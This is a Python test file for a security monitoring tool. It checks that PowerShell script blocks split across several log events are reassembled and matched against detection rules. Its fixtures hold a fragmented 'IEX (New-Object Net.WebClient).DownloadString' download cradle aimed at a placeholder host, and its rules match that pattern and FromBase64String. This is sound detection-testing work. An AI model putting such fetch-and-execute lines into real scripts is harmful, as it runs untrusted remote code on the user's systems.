"""PowerShell 4104 script blocks split across events are evaluated whole."""
import json
from datetime import datetime, timedelta, timezone

import pytest

import db
import detection
import script_assembly
from listener import Storage, parse_syslog
from rules import RuleEngine


def fragment(part, total, text, block="0f6a1c2e-1111-2222-3333-444455556666", host="HMSWEB1"):
    raw = dict(EventID=4104, Channel="Microsoft-Windows-PowerShell/Operational",
               SourceName="Microsoft-Windows-PowerShell", Hostname=host,
               EventTime="2026-10-15T22:56:35+08:00", ScriptBlockText=text,
               ScriptBlockId=block, MessageNumber=part, MessageTotal=total)
    return parse_syslog(json.dumps(raw), "10.0.0.10")


def rule(rule_id, value):
    return {"id": rule_id, "name": rule_id, "kind": "match", "severity": "warning", "enabled": True,
            "conditions": [{"field": "event.kind", "op": "equals", "value": "script_execution"},
                           {"field": "script.text", "op": "contains", "value": value}]}


@pytest.fixture
def store(tmp_path):
    obj = Storage(db_config=db.config_from_path(str(tmp_path / "test.db")))
    cfg = detection.defaults()
    cfg["hosts"] = [{"hostname": "HMSWEB1", "timezone": "Asia/Taipei", "groups": [], "roles": []}]
    cfg["rules"] += [rule("download_cradle", "DownloadString"), rule("encoded", "FromBase64String")]
    detection.save_config(obj.conn, cfg, "analyst-admin")
    yield obj
    obj.close()


def ingest(store, engine, event):
    log_id = store.insert_log(event, fields=event["_normalized"])
    engine.process(log_id, event)
    return log_id


def alerts(store, name):
    return store.conn.execute("SELECT * FROM alerts WHERE rule_name=? ORDER BY id", (name,)).fetchall()


def test_pattern_across_fragment_boundary_alerts_once_with_every_fragment(store):
    engine = RuleEngine(store)
    ids = [ingest(store, engine, fragment(2, 3, "Client).Downlo")),
           ingest(store, engine, fragment(1, 3, "IEX (New-Object Net.Web"))]
    assert not alerts(store, "download_cradle")
    ids.append(ingest(store, engine, fragment(3, 3, "adString('http://example.invalid/a')")))
    rows = alerts(store, "download_cradle")
    assert len(rows) == 1
    assert rows[0]["log_ids"] == ",".join(map(str, [ids[1], ids[0], ids[2]]))
    evidence = detection.describe_alert(dict(rows[0]))["detection_evidence"]
    assert "reassembled from 3 events" in evidence["reason"]
    assert evidence["fields"]["script.reassembled"] == "true"
    assert store.conn.execute("SELECT COUNT(*) AS n FROM script_fragments").fetchone()["n"] == 0


def test_rule_matched_by_one_fragment_is_not_raised_again(store):
    engine = RuleEngine(store)
    ingest(store, engine, fragment(1, 2, "[Convert]::FromBase64String($x); (New-Object Net.WebClient).Down"))
    ingest(store, engine, fragment(2, 2, "loadString('http://example.invalid')"))
    assert len(alerts(store, "encoded")) == 1
    assert len(alerts(store, "download_cradle")) == 1


def test_incomplete_or_inconsistent_blocks_do_not_assemble_and_expire(store):
    engine = RuleEngine(store)
    ingest(store, engine, fragment(1, 2, "IEX (New-Object Net.WebClient).Down"))
    ingest(store, engine, fragment(2, 3, "loadString('x')"))
    ingest(store, engine, fragment(2, 2, "loadString('x')", host="OTHERHOST"))
    assert not alerts(store, "download_cradle")
    later = datetime.now(timezone.utc) + timedelta(seconds=script_assembly.RETENTION_SECONDS + 1)
    single = fragment(1, 2, "x", block="another")["_normalized"]
    assert script_assembly.observe(store.conn, single, 999, now=later) is None
    rows = store.conn.execute("SELECT script_id FROM script_fragments").fetchall()
    assert [row["script_id"] for row in rows] == ["another"]


def test_duplicate_fragment_is_ignored_and_single_part_blocks_are_not_stored(store):
    engine = RuleEngine(store)
    ingest(store, engine, fragment(1, 1, "Get-Process"))
    assert store.conn.execute("SELECT COUNT(*) AS n FROM script_fragments").fetchone()["n"] == 0
    ingest(store, engine, fragment(1, 2, "IEX (New-Object Net.WebClient).Down"))
    ingest(store, engine, fragment(1, 2, "replayed copy"))
    ingest(store, engine, fragment(2, 2, "loadString('x')"))
    assert len(alerts(store, "download_cradle")) == 1


@pytest.mark.parametrize("override", [{"script.parts": str(script_assembly.MAX_PARTS + 1)},
                                      {"script.part": "0"}, {"script.id": ""}, {"script.parts": "x"}])
def test_out_of_bounds_fragment_metadata_is_not_kept(override):
    fields = {**fragment(1, 2, "x")["_normalized"], **override}
    assert script_assembly.fragment_key(fields) is None


def test_durable_rules_stage_reassembles_and_rolls_back_with_the_event(tmp_path):
    """Fragments are stored in each event's rules transaction (deferred commit)."""
    from event_work import EventWorker, store_batch
    from ingest_journal import Journal
    from normalize import FieldIndexer

    config = db.config_from_path(str(tmp_path / "durable.db"))
    config["journal"] = {"path": str(tmp_path / "journal")}
    setup = Storage(db_config=config)
    cfg = detection.defaults()
    cfg["rules"].append(rule("download_cradle", "DownloadString"))
    detection.save_config(setup.conn, cfg, "analyst-admin")
    setup.close()
    journal = Journal(config)
    for event in (fragment(1, 2, "IEX (New-Object Net.WebClient).Down"), fragment(2, 2, "loadString('x')")):
        journal.submit(event["raw"], "10.0.0.10")
    store = Storage(db_config=config)
    try:
        indexer = FieldIndexer(store, background=False)
        while rows := journal.next_batch(0, 1):
            store_batch(store, rows, indexer.extract)
            journal.acknowledge(rows)
    finally:
        store.close()
    worker = EventWorker(config)
    try:
        assert worker.run_once("rules")
        assert worker.real.execute("SELECT COUNT(*) AS n FROM script_fragments").fetchone()["n"] == 1
        original = detection.emit
        def fail(*args, **kwargs):
            raise RuntimeError("synthetic alert write failure")
        detection.emit = fail
        try:
            with pytest.raises(RuntimeError):
                worker.run_once("rules")
        finally:
            detection.emit = original
        # The failed event's fragment write rolled back with it; part 1 stays.
        assert worker.real.execute("SELECT COUNT(*) AS n FROM script_fragments").fetchone()["n"] == 1
        worker.real.execute("UPDATE event_work SET rules_retry=0")
        worker.real.commit()
        assert worker.run_once("rules")
        rows = worker.real.execute("SELECT log_ids FROM alerts WHERE rule_name='download_cradle'").fetchall()
        assert len(rows) == 1 and len(rows[0]["log_ids"].split(",")) == 2
        assert worker.real.execute("SELECT COUNT(*) AS n FROM script_fragments").fetchone()["n"] == 0
    finally:
        worker.close()


def test_non_fragment_windows_events_do_not_touch_the_database():
    """Single-part script blocks and process events skip reassembly entirely."""
    import threading
    from rules import RuleEngine

    class Sink:                       # like the capacity benchmark: no .conn
        lock = threading.RLock()

        def insert_alert(self, **_kw):
            return None

    engine = RuleEngine(Sink())
    errors = engine.errors
    engine.process(1, fragment(1, 1, "Get-Process"))
    event = parse_syslog(json.dumps({"EventID": 4688, "Channel": "Security",
                                     "SourceName": "Microsoft-Windows-Security-Auditing", "Hostname": "HMSWEB1",
                                     "NewProcessName": r"C:\\Windows\\System32\\notepad.exe",
                                     "EventTime": "2026-10-15T10:00:00+08:00"}), "10.0.0.10")
    engine.process(2, event)
    assert engine.errors == errors
